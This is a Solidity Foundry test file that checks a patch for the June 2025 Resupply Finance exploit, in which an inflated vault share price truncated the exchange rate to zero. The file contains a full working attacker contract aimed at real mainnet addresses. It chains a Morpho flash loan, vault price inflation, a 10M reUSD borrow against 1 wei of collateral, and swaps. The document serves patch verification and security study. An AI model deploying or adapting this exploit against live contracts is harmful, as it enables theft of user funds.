// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Resupply Finance (June 2025) zero-exchange-rate borrow.
//
// The fix (patch/fix.diff) is Resupply's own commit d84b3bf ("revert on abnormal price"):
// ResupplyPairCore._updateExchangeRate() reverts with InvalidOraclePrice() when the oracle
// price is above 1e22, instead of computing 1e36 / price, which truncated to 0 for the
// attacker's inflated ~2e36 vault share price. The patched runtime in
// patch/runtime/<address>.hex is the patched source compiled with the on-chain contract's
// exact compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-06-ResupplyFi_exp --match-path test/ResupplyFi_patch.sol -vv

interface IERC20P {
    function approve(address, uint256) external;
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external;
    function totalSupply() external view returns (uint256);
}

interface ICurvePoolP {
    function exchange(int128, int128, uint256, uint256) external;
}

interface ICurveLendVaultP {
    function mint(uint256) external;
    function deposit(uint256) external returns (uint256);
    function approve(address, uint256) external;
    function balanceOf(address) external view returns (uint256);
    function convertToAssets(uint256) external view returns (uint256);
    function redeem(uint256, address, address) external;
}

interface IResupplyPairP {
    function addCollateralVault(uint256, address) external;
    function borrow(uint256, uint256, address) external;
    function userCollateralBalance(address) external returns (uint256);
    function userBorrowShares(address) external view returns (uint256);
    function exchangeRateInfo() external view returns (address oracle, uint96 lastTimestamp, uint256 exchangeRate);
}

interface IMorphoBlueP {
    function flashLoan(address, uint256, bytes calldata) external;
}

IERC20P constant USDC = IERC20P(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20P constant CRVUSD = IERC20P(0xf939E0A03FB07F59A73314E73794Be0E57ac1b4E);
ICurveLendVaultP constant SCRVUSD = ICurveLendVaultP(0x0655977FEb2f289A4aB78af67BAB0d17aAb84367);
IERC20P constant REUSD = IERC20P(0x57aB1E0003F623289CD798B1824Be09a793e4Bec);
IMorphoBlueP constant MORPHO = IMorphoBlueP(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
ICurvePoolP constant CURVE_USDC_CRVUSD = ICurvePoolP(0x4DEcE678ceceb27446b35C672dC7d61F30bAD69E);
ICurveLendVaultP constant COLLATERAL_VAULT = ICurveLendVaultP(0x01144442fba7aDccB5C9DC9cF33dd009D50A9e1D);
IResupplyPairP constant PAIR = IResupplyPairP(0x6e90c85a495d54c6d7E1f3400FEF1f6e59f86bd6);
ICurvePoolP constant CURVE_REUSD = ICurvePoolP(0xc522A6606BBA746d7960404F22a3DB936B6F4F50);
address constant CRVUSD_CONTROLLER = 0x89707721927d7aaeeee513797A8d6cBbD0e08f41;

/// The DeFiHackLabs attack from test/ResupplyFi_exp.sol (inline in the test contract there),
/// moved into its own contract so it can run against both versions.
contract ResupplyAttacker {
    uint256 private constant flashLoanAmount = 4000 * 1e6; // 4,000 USDC
    uint256 private constant crvUsdTransferAmount = 2000 * 1e18; // 2,000 crvUSD
    uint256 private constant sCrvUsdMintAmount = 1;
    uint256 private constant borrowAmount = 10_000_000 * 1e18; // 10,000,000 reUSD
    uint256 private constant redeemAmount = 9_339_517.438774046 ether;
    uint256 private constant finalExchangeAmount = 9_813_732.715269934 ether;

    function run() external {
        USDC.approve(address(MORPHO), type(uint256).max);
        MORPHO.flashLoan(address(USDC), flashLoanAmount, hex"");
    }

    function onMorphoFlashLoan(uint256, bytes calldata) external {
        require(msg.sender == address(MORPHO), "Caller is not MorphoBlue");
        USDC.approve(address(CURVE_USDC_CRVUSD), type(uint256).max);
        CURVE_USDC_CRVUSD.exchange(0, 1, flashLoanAmount, 0);

        CRVUSD.transfer(CRVUSD_CONTROLLER, crvUsdTransferAmount);
        CRVUSD.approve(address(COLLATERAL_VAULT), type(uint256).max);
        COLLATERAL_VAULT.mint(sCrvUsdMintAmount);

        COLLATERAL_VAULT.approve(address(PAIR), type(uint256).max);
        PAIR.addCollateralVault(sCrvUsdMintAmount, address(this));
        PAIR.borrow(borrowAmount, 0, address(this));
        REUSD.approve(address(CURVE_REUSD), type(uint256).max);
        CURVE_REUSD.exchange(0, 1, REUSD.balanceOf(address(this)), 0);

        SCRVUSD.redeem(redeemAmount, address(this), address(this));
        CRVUSD.approve(address(CURVE_USDC_CRVUSD), type(uint256).max);
        CURVE_USDC_CRVUSD.exchange(1, 0, finalExchangeAmount, 0);
    }
}

contract ResupplyFiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x6e90c85a495d54c6d7e1f3400fef1f6e59f86bd6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 22_785_460);
        vm.label(address(PAIR), "ResupplyPair");
        vm.label(address(COLLATERAL_VAULT), "CurveLend crvUSD/wstUSR vault");
    }

    function _applyPatch() internal {
        vm.etch(address(PAIR), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched pair lends 10M reUSD against 1 wei of collateral.
    function test_vulnerable_borrowsAgainstOneWei() public {
        uint256 reUsdSupplyBefore = REUSD.totalSupply();
        ResupplyAttacker attacker = new ResupplyAttacker();
        attacker.run();
        (,, uint256 rate) = PAIR.exchangeRateInfo();
        emit log_named_uint("vulnerable: stored exchange rate", rate);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: reUSD minted", REUSD.totalSupply() - reUsdSupplyBefore, 18);
        assertEq(rate, 0, "exchange rate truncated to 0");
        assertGt(USDC.balanceOf(address(attacker)), 9_000_000e6, "attacker profits > 9M USDC");
        assertEq(PAIR.userCollateralBalance(address(attacker)), 1, "1 wei of collateral backs the loan");
        assertGt(PAIR.userBorrowShares(address(attacker)), 0, "debt was opened");
    }

    /// The patched pair: the same attack reverts in borrow(); nothing is minted or lost.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 reUsdSupplyBefore = REUSD.totalSupply();
        (,, uint256 rateBefore) = PAIR.exchangeRateInfo();
        ResupplyAttacker attacker = new ResupplyAttacker();

        vm.expectRevert(abi.encodeWithSignature("InvalidOraclePrice()"));
        attacker.run();

        (,, uint256 rateAfter) = PAIR.exchangeRateInfo();
        emit log_named_decimal_uint("patched: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: reUSD supply change", REUSD.totalSupply() - reUsdSupplyBefore, 18);
        emit log_named_uint("patched: stored exchange rate", rateAfter);
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(REUSD.totalSupply(), reUsdSupplyBefore, "no reUSD minted");
        assertEq(PAIR.userBorrowShares(address(attacker)), 0, "no debt opened");
        assertEq(rateAfter, rateBefore, "exchange rate never set to 0");
    }

    /// The patch keeps the market usable: an honest depositor with real collateral at the
    /// normal ~1e15 CurveLend share price borrows; an over-LTV borrow is still refused.
    function test_patched_honestBorrowStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(CRVUSD), alice, 5_000e18);

        vm.startPrank(alice);
        CRVUSD.approve(address(COLLATERAL_VAULT), type(uint256).max);
        uint256 shares = COLLATERAL_VAULT.deposit(3_000e18);
        uint256 price = COLLATERAL_VAULT.convertToAssets(1e18);
        emit log_named_uint("honest: vault price convertToAssets(1e18)", price);
        assertLe(price, 1e22, "honest price is under the 1e22 ceiling");

        COLLATERAL_VAULT.approve(address(PAIR), type(uint256).max);
        PAIR.addCollateralVault(shares, alice);
        PAIR.borrow(1_000e18, 0, alice);
        vm.stopPrank();

        (,, uint256 rate) = PAIR.exchangeRateInfo();
        emit log_named_uint("honest: stored exchange rate", rate);
        emit log_named_decimal_uint("honest: alice reUSD", REUSD.balanceOf(alice), 18);
        assertEq(rate, 1e36 / price, "exchange rate = 1e36 / price, non-zero");
        assertEq(REUSD.balanceOf(alice), 1_000e18, "alice receives the borrowed reUSD");
        assertGt(PAIR.userBorrowShares(alice), 0, "debt recorded");

        // 3,000 crvUSD of collateral at 95% max LTV cannot back 3,000 reUSD more.
        vm.prank(alice);
        vm.expectRevert();
        PAIR.borrow(3_000e18, 0, alice);
    }
}
